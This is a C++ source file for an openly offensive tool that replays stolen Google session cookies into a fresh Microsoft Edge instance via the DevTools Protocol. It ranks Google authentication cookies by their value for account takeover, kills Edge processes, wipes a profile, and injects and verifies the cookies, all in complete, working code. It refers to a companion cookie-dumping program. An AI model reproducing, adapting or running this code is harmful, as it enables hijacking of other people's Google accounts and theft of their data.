// inject_cookies_edge.cpp - inject stolen cookies into a fresh Edge via CDP
//
// usage: inject_cookies_edge.exe [cookie_file.json] [--min-tier N] [--tiers 1,2,3]
//
// defaults:
//   cookie_file = Stolen_Google_Cookies_Tier.json
//   min_tier    = 4 (all tiers)
//
// build: cl /EHsc /std:c++17 /I include inject_cookies_edge.cpp /link winhttp.lib
// deps:  nlohmann/json (json.hpp) - https://github.com/nlohmann/json

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winhttp.h>

#include <nlohmann/json.hpp>

#include <string>
#include <vector>
#include <map>
#include <set>
#include <iostream>
#include <fstream>
#include <sstream>
#include <chrono>
#include <thread>
#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstdlib>

#pragma comment(lib, "winhttp.lib")

using json = nlohmann::json;

// -- config --------------------------------------------------------------

static const std::wstring EDGE_PATH   = L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe";
static const std::wstring EDGE_PROFILE = L"C:\\Temp\\Edge_CDP_Inject";
static const std::wstring DEFAULT_COOKIE_FILE = L"Stolen_Google_Cookies_Tier.json";
static const int DEBUG_PORT = 9222;

// -- tiers ---------------------------------------------------------------
// same as dump_cookies.cpp - kept in sync by hand

static const std::set<std::string> TIER1 = {
    "SID", "HSID", "SSID", "APISID", "SAPISID",
    "__Secure-1PSID", "__Secure-3PSID",
    "__Secure-1PSIDTS", "__Secure-3PSIDTS",
    "__Secure-1PSIDCC", "__Secure-3PSIDCC",
    "__Secure-1PAPISID", "__Secure-3PAPISID",
    "SIDCC", "LSID",
};
static const std::set<std::string> TIER2 = {
    "OSID", "__Secure-OSID",
    "__Host-GAPS", "__Host-GAPSTS",
    "__Host-1PLSID", "__Host-3PLSID",
    "ACCOUNT_CHOOSER",
    "__Secure-1PSIDRTS", "__Secure-3PSIDRTS",
    "SAPISIDHASH",
};
static const std::set<std::string> TIER3 = {
    "NID", "AEC", "SNID", "DV", "OTZ", "COMPASS",
    "SEARCH_SAMESITE", "__Secure-STRP",
};

static int tier_of(const std::string& name) {
    if (TIER1.count(name)) return 1;
    if (TIER2.count(name)) return 2;
    if (TIER3.count(name)) return 3;
    return 4;
}

static const char* tier_name(int t) {
    switch (t) {
        case 1: return "CRITICAL";
        case 2: return "IMPORTANT";
        case 3: return "USEFUL";
        default: return "NOISE";
    }
}

static std::string to_utf8(const std::wstring& ws) {
    if (ws.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, ws.c_str(), (int)ws.size(),
                                nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string out(n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, ws.c_str(), (int)ws.size(),
                        &out[0], n, nullptr, nullptr);
    return out;
}

// -- edge process management ---------------------------------------------
// edge spawns more helpers than chrome (webview2, proxy, etc) - need to
// kill all of them or the profile lock survives and next launch fails

static void kill_edge() {
    const wchar_t* procs[] = {
        L"msedge.exe",
        L"msedgewebview2.exe",
        L"msedge_proxy.exe",
        L"msedge_shutdown_helper.exe",
        L"MicrosoftEdgeUpdate.exe",
    };
    for (auto* p : procs) {
        std::wstring cmd = L"cmd.exe /c taskkill /F /IM ";
        cmd += p;
        cmd += L" /T >nul 2>&1";
        STARTUPINFOW si{}; si.cb = sizeof(si);
        PROCESS_INFORMATION pi{};
        if (CreateProcessW(nullptr, &cmd[0], nullptr, nullptr, FALSE,
                           CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 3000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    std::this_thread::sleep_for(std::chrono::seconds(4)); // startup boost lingers
}

static bool launch_edge(const std::wstring& profile, int port) {
    std::wstring cmd = L"\"" + EDGE_PATH + L"\"";
    cmd += L" --remote-debugging-port=" + std::to_wstring(port);
    cmd += L" --user-data-dir=\"" + profile + L"\"";
    cmd += L" --no-first-run --no-default-browser-check";
    cmd += L" --remote-allow-origins=*";
    cmd += L" --disable-sync";
    cmd += L" --no-service-autorun";
    cmd += L" --disable-features=msEdgeWelcomePage,msEdgeSync,"
           L"msEdgeCollections,msEdgeSidebarV2,msEdgeTrackingPrevention";

    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(nullptr, &cmd[0], nullptr, nullptr, FALSE,
                        0, nullptr, nullptr, &si, &pi))
        return false;
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return true;
}

// -- http / cdp transport ------------------------------------------------

static HINTERNET g_http = nullptr;

static bool http_init() {
    g_http = WinHttpOpen(L"CDP-CookieInject-Edge/1.0",
                         WINHTTP_ACCESS_TYPE_NO_PROXY,
                         WINHTTP_NO_PROXY_NAME,
                         WINHTTP_NO_PROXY_BYPASS, 0);
    if (!g_http) return false;
    WinHttpSetTimeouts(g_http, 500, 500, 10000, 10000);
    return true;
}

static std::string http_get(const std::wstring& host, int port, const std::wstring& path) {
    HINTERNET hc = WinHttpConnect(g_http, host.c_str(), port, 0);
    if (!hc) return {};

    HINTERNET hr = WinHttpOpenRequest(hc, L"GET", path.c_str(), nullptr,
                                      WINHTTP_NO_REFERER,
                                      WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hr) { WinHttpCloseHandle(hc); return {}; }

    std::string body;
    if (WinHttpSendRequest(hr, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                           WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(hr, nullptr)) {
        DWORD avail = 0;
        while (WinHttpQueryDataAvailable(hr, &avail) && avail > 0) {
            std::vector<char> buf(avail);
            DWORD read = 0;
            if (WinHttpReadData(hr, buf.data(), avail, &read) && read)
                body.append(buf.data(), read);
        }
    }

    WinHttpCloseHandle(hr);
    WinHttpCloseHandle(hc);
    return body;
}

// 30s timeout not 20 - watched it take 22s once on a cold boot after
// edge's startup boost thing
static bool wait_for_cdp(int port, int timeout_s = 30) {
    for (int i = 0; i < timeout_s; ++i) {
        if (!http_get(L"127.0.0.1", port, L"/json/version").empty())
            return true;
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
    return false;
}

// -- websocket ----------------------------------------------------------

struct ws_conn {
    HINTERNET hc = nullptr;
    HINTERNET hws = nullptr;
    ~ws_conn() {
        if (hws) WinHttpCloseHandle(hws);
        if (hc)  WinHttpCloseHandle(hc);
    }
};

static bool ws_connect(ws_conn& c, const std::wstring& path) {
    c.hc = WinHttpConnect(g_http, L"127.0.0.1", DEBUG_PORT, 0);
    if (!c.hc) return false;

    HINTERNET hr = WinHttpOpenRequest(c.hc, L"GET", path.c_str(), nullptr,
                                      WINHTTP_NO_REFERER,
                                      WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hr) return false;

    if (!WinHttpSetOption(hr, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, nullptr, 0)) {
        WinHttpCloseHandle(hr);
        return false;
    }

    if (!WinHttpSendRequest(hr, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hr, nullptr)) {
        WinHttpCloseHandle(hr);
        return false;
    }

    DWORD status = 0, sz = sizeof(status);
    WinHttpQueryHeaders(hr,
                        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        nullptr, &status, &sz, nullptr);
    if (status != 101) {
        WinHttpCloseHandle(hr);
        return false;
    }

    c.hws = WinHttpWebSocketCompleteUpgrade(hr, 0);
    WinHttpCloseHandle(hr);
    return c.hws != nullptr;
}

static bool ws_send(HINTERNET hws, const std::string& s) {
    return WinHttpWebSocketSend(hws,
        WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE,
        (PVOID)s.data(), (DWORD)s.size()) == ERROR_SUCCESS;
}

static std::string ws_recv(HINTERNET hws, int timeout_ms = 15000) {
    std::string acc;
    ULONGLONG t0 = GetTickCount64();

    while ((int)(GetTickCount64() - t0) < timeout_ms) {
        std::vector<char> buf(1024 * 1024);
        DWORD read = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE type = WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE;

        DWORD err = WinHttpWebSocketReceive(hws, buf.data(), (DWORD)buf.size(),
                                            &read, &type);
        if (err != ERROR_SUCCESS) return {};

        switch (type) {
            case WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE:
                acc.append(buf.data(), read);
                return acc;
            case WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE:
                acc.append(buf.data(), read);
                continue;
            case WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE:
                return acc;
            default:
                continue;
        }
    }
    return {};
}

// -- cdp -----------------------------------------------------------------

static int g_id = 0;

static std::string cdp_send(HINTERNET hws, const std::string& method,
                            const std::string& params = "") {
    int mid = ++g_id;
    std::string msg = "{\"id\":" + std::to_string(mid) +
                      ",\"method\":\"" + method + "\"";
    if (!params.empty()) msg += ",\"params\":" + params;
    msg += "}";

    if (!ws_send(hws, msg)) return {};

    for (int i = 0; i < 100; ++i) {
        std::string r = ws_recv(hws);
        if (r.empty()) return {};
        try {
            auto j = json::parse(r);
            if (j.value("id", -1) == mid) return r;
        } catch (...) {}
    }
    return {};
}

// cdp_send returns the raw JSON even when it's an error response - so
// !empty() is not a success check. this is.
static bool cdp_ok(const std::string& r) {
    if (r.empty()) return false;
    try {
        auto j = json::parse(r);
        return !j.contains("error");
    } catch (...) {
        return false;
    }
}

// -- cookie sanitizer ----------------------------------------------------
// strips _tier/_tier_name (CDP rejects unknown fields on setCookies)
// __Host- needs no leading dot + path=/ + secure
// __Secure- needs secure=true

static bool sanitize_cookie(const json& in, json& out) {
    if (!in.contains("name") || !in["name"].is_string()) return false;
    std::string name = in["name"].get<std::string>();
    if (name.empty()) return false;
    for (char c : name) {
        if (c == ';' || c == ' ' || c == '\t' || c == '\n' ||
            c == '\r' || c == ',' || c == '=') return false;
    }

    if (!in.contains("value") || !in["value"].is_string()) return false;
    std::string value = in["value"].get<std::string>();

    if (!in.contains("domain") || !in["domain"].is_string()) return false;
    std::string domain = in["domain"].get<std::string>();
    if (domain.empty()) return false;

    bool is_host = name.rfind("__Host-", 0) == 0;
    bool is_sec  = name.rfind("__Secure-", 0) == 0;

    out = json::object();
    out["name"] = name;
    out["value"] = value;

    // __Host- cookies can't have a leading dot - but CDP returns them
    // without one anyway (host-only), so if there's no dot to strip,
    // substr(1) eats the first character of the hostname. took me too
    // long to notice that.
    out["domain"] = (is_host && !domain.empty() && domain[0] == '.')
                    ? domain.substr(1) : domain;

    out["path"] = is_host ? "/" : (in.contains("path") && in["path"].is_string()
                                       ? in["path"].get<std::string>() : "/");

    bool secure = false;
    if (is_host || is_sec) secure = true;
    else if (in.contains("secure") && in["secure"].is_boolean())
        secure = in["secure"].get<bool>();
    out["secure"] = secure;

    bool httpOnly = false;
    if (in.contains("httpOnly") && in["httpOnly"].is_boolean())
        httpOnly = in["httpOnly"].get<bool>();
    out["httpOnly"] = httpOnly;

    if (in.contains("expires") && in["expires"].is_number()) {
        double exp = in["expires"].get<double>();
        if (exp > 0) out["expires"] = exp;
    }

    if (in.contains("sameSite") && in["sameSite"].is_string()) {
        std::string ss = in["sameSite"].get<std::string>();
        if (ss == "Strict" || ss == "Lax" || ss == "None") {
            out["sameSite"] = ss;
            if (ss == "None" && !out["secure"].get<bool>())
                out["secure"] = true;
        }
    }

    // CHIPS partitioned cookie - carry the partition key through or it
    // replays as an unpartitioned cookie (wrong scope). don't affect tier 1
    // since none of the session cookies are partitioned.
    if (in.contains("partitionKey") && in["partitionKey"].is_object())
        out["partitionKey"] = in["partitionKey"];

    return true;
}

// -- injection with per-cookie fallback ----------------------------------
// edge rejects the whole batch if one cookie has an invalid field
// -> fall back to per-cookie, then per-cookie with url variant

static int inject_cookies(HINTERNET hws, const std::vector<json>& cookies) {
    if (cookies.empty()) return 0;

    std::cout << "[*] batch inject: " << cookies.size() << " cookies...\n";
    json batch = json::object();
    batch["cookies"] = cookies;
    std::string r = cdp_send(hws, "Network.setCookies", batch.dump());
    if (cdp_ok(r)) {
        std::cout << "[+] batch inject succeeded\n";
        return (int)cookies.size();
    }

    std::cout << "[*] batch failed - per-cookie fallback\n";

    int ok = 0, fail = 0;
    for (size_t i = 0; i < cookies.size(); ++i) {
        json one = json::object();
        one["cookies"] = json::array({cookies[i]});
        std::string resp = cdp_send(hws, "Network.setCookies", one.dump());
        if (cdp_ok(resp)) {
            ++ok;
            continue;
        }

        // second try: url variant instead of domain+path
        json u = cookies[i];
        std::string dom = u.value("domain", "");
        std::string pth = u.value("path", "/");
        if (!dom.empty()) {
            if (dom[0] == '.') dom = dom.substr(1);
            std::string url = "https://" + dom + pth;
            json alt = json::object();
            alt["name"] = u["name"];
            alt["value"] = u["value"];
            alt["url"] = url;
            alt["secure"] = u.value("secure", false);
            alt["httpOnly"] = u.value("httpOnly", false);
            if (u.contains("expires")) alt["expires"] = u["expires"];
            if (u.contains("sameSite")) alt["sameSite"] = u["sameSite"];

            json one2 = json::object();
            one2["cookies"] = json::array({alt});
            std::string resp2 = cdp_send(hws, "Network.setCookies", one2.dump());
            if (cdp_ok(resp2)) {
                ++ok;
                continue;
            }
        }

        ++fail;
        if (fail <= 10) {
            std::printf("    [!] failed: %-25s %-22s\n",
                        cookies[i].value("domain", "").c_str(),
                        cookies[i].value("name", "").c_str());
        }
    }

    std::printf("[*] per-cookie: %d/%d ok, %d failed\n", ok, (int)cookies.size(), fail);
    return ok;
}

static void verify_jar(HINTERNET hws, size_t expected) {
    std::cout << "\n[*] verifying jar contents...\n";
    std::this_thread::sleep_for(std::chrono::milliseconds(500));
    std::string resp = cdp_send(hws, "Network.getAllCookies");
    if (resp.empty()) { std::cout << "[-] getAllCookies failed\n"; return; }

    try {
        auto j = json::parse(resp);
        if (!j.contains("result") || !j["result"].contains("cookies")) return;
        auto& cookies = j["result"]["cookies"];
        int crit = 0, total = 0;
        for (auto& c : cookies) {
            ++total;
            int t = tier_of(c.value("name", ""));
            if (t == 1) ++crit;
        }
        std::printf("    jar has %d cookies (expected ~%zu)\n", total, expected);
        std::printf("    critical in jar: %d\n", crit);
    } catch (std::exception& e) {
        std::cout << "[-] jar parse: " << e.what() << "\n";
    }
}

// -- main ----------------------------------------------------------------

int main(int argc, char** argv) {
    std::wstring cookie_file = DEFAULT_COOKIE_FILE;
    int min_tier = 4;
    std::set<int> explicit_tiers;
    bool use_explicit = false;

    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--min-tier" && i + 1 < argc) {
            try { min_tier = std::stoi(argv[++i]); }
            catch (...) { std::cout << "[-] bad --min-tier value\n"; return 1; }
        } else if (a == "--tiers" && i + 1 < argc) {
            use_explicit = true;
            std::stringstream ss(argv[++i]);
            std::string tok;
            while (std::getline(ss, tok, ',')) {
                try { explicit_tiers.insert(std::stoi(tok)); }
                catch (...) { std::cout << "[-] bad --tiers value\n"; return 1; }
            }
        } else if (!a.empty() && a[0] != '-') {
            cookie_file.assign(a.begin(), a.end());
        }
    }

    auto keep_tier = [&](int t) {
        if (use_explicit) return explicit_tiers.count(t) > 0;
        return t <= min_tier;
    };

    std::cout << "=== cookie inject (EDGE) ===\n";
    std::wcout << L"    cookie file : " << cookie_file << L"\n";
    std::wcout << L"    edge path   : " << EDGE_PATH << L"\n";
    std::wcout << L"    profile     : " << EDGE_PROFILE << L"\n";

    if (use_explicit) {
        std::cout << "    tier filter : explicit {";
        for (int t : explicit_tiers) std::cout << t << " ";
        std::cout << "}\n";
    } else if (min_tier < 4) {
        std::cout << "    tier filter : <= tier " << min_tier << "\n";
    } else {
        std::cout << "    tier filter : all tiers (1-4)\n";
    }

    // --- load cookies ---
    std::ifstream cf(cookie_file);
    if (!cf.is_open()) {
        std::cout << "[-] cannot open " << to_utf8(cookie_file) << "\n";
        return 1;
    }

    json all_cookies;
    try {
        cf >> all_cookies;
    } catch (std::exception& e) {
        std::cout << "[-] parse failed: " << e.what() << "\n";
        return 1;
    }
    cf.close();

    if (!all_cookies.is_array()) {
        std::cout << "[-] cookie file is not a JSON array\n";
        return 1;
    }

    // --- filter + sanitize ---
    std::vector<json> payload;
    int t1 = 0, t2 = 0, t3 = 0, t4 = 0;
    for (auto& c : all_cookies) {
        std::string nm = c.value("name", "");
        int t = tier_of(nm);
        if (!keep_tier(t)) continue;

        json san;
        if (!sanitize_cookie(c, san)) continue;

        switch (t) {
            case 1: ++t1; break;
            case 2: ++t2; break;
            case 3: ++t3; break;
            default: ++t4; break;
        }
        payload.push_back(san);
    }

    std::cout << "[*] loaded " << all_cookies.size() << " cookies from file\n";
    std::cout << "[*] after filter + sanitize: " << payload.size() << "\n";
    std::printf("    TIER 1 CRITICAL  : %d\n", t1);
    std::printf("    TIER 2 IMPORTANT : %d\n", t2);
    std::printf("    TIER 3 USEFUL    : %d\n", t3);
    std::printf("    TIER 4 NOISE     : %d\n", t4);

    if (payload.empty()) {
        std::cout << "[-] no cookies to inject\n";
        return 1;
    }

    if (!http_init()) { std::cout << "[-] WinHTTP init failed\n"; return 1; }

    // --- kill edge + wipe profile ---
    kill_edge();
    if (GetFileAttributesW(EDGE_PROFILE.c_str()) != INVALID_FILE_ATTRIBUTES) {
        std::wstring cmd = L"cmd.exe /c rmdir /S /Q \"" + EDGE_PROFILE + L"\" >nul 2>&1";
        STARTUPINFOW si{}; si.cb = sizeof(si);
        PROCESS_INFORMATION pi{};
        if (CreateProcessW(nullptr, &cmd[0], nullptr, nullptr, FALSE,
                           CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 5000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    std::this_thread::sleep_for(std::chrono::seconds(1));

    // --- launch edge ---
    std::cout << "[*] launching Edge...\n";
    if (!launch_edge(EDGE_PROFILE, DEBUG_PORT)) {
        std::cout << "[-] Edge failed to start\n";
        return 1;
    }
    std::cout << "[*] waiting for CDP (Edge is slow - up to 30s)...\n";
    if (!wait_for_cdp(DEBUG_PORT)) {
        std::cout << "[-] CDP never came up\n";
        return 1;
    }

    // --- find page tab ---
    std::string tabs = http_get(L"127.0.0.1", DEBUG_PORT, L"/json");
    if (tabs.empty()) { std::cout << "[-] no /json\n"; return 1; }

    std::wstring ws_url;
    try {
        for (auto& t : json::parse(tabs)) {
            if (t.value("type", "") == "page") {
                auto u = t.value("webSocketDebuggerUrl", "");
                if (!u.empty()) { ws_url.assign(u.begin(), u.end()); break; }
            }
        }
    } catch (std::exception& e) {
        std::cout << "[-] /json parse: " << e.what() << "\n";
        return 1;
    }
    if (ws_url.empty()) { std::cout << "[-] no page tab\n"; return 1; }

    std::wstring ws_path;
    auto sep = ws_url.find(L"://");
    if (sep != std::wstring::npos) {
        auto p = ws_url.find(L"/", sep + 3);
        if (p != std::wstring::npos) ws_path = ws_url.substr(p);
    }
    if (ws_path.empty()) { std::cout << "[-] bad WS url\n"; return 1; }

    std::cout << "[*] connecting WS: " << to_utf8(ws_path) << "\n";

    ws_conn c;
    if (!ws_connect(c, ws_path)) {
        std::cout << "[-] WS connect failed\n";
        return 1;
    }

    // --- enable network + navigate first ---
    // .google.com cookies need the tab on the domain before they stick
    cdp_send(c.hws, "Network.enable");
    std::this_thread::sleep_for(std::chrono::milliseconds(500));

    std::cout << "[*] navigating to google.com to set cookie context...\n";
    cdp_send(c.hws, "Page.navigate", "{\"url\":\"https://www.google.com\"}");
    std::this_thread::sleep_for(std::chrono::seconds(3));

    // --- inject ---
    int injected = inject_cookies(c.hws, payload);

    // --- verify jar ---
    verify_jar(c.hws, payload.size());

    WinHttpWebSocketClose(c.hws, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, nullptr, 0);

    std::cout << "\n========================================\n";
    std::cout << "injected: " << injected << " / " << payload.size() << "\n";
    std::cout << "========================================\n";

    if (g_http) WinHttpCloseHandle(g_http);
    return injected > 0 ? 0 : 1;
}
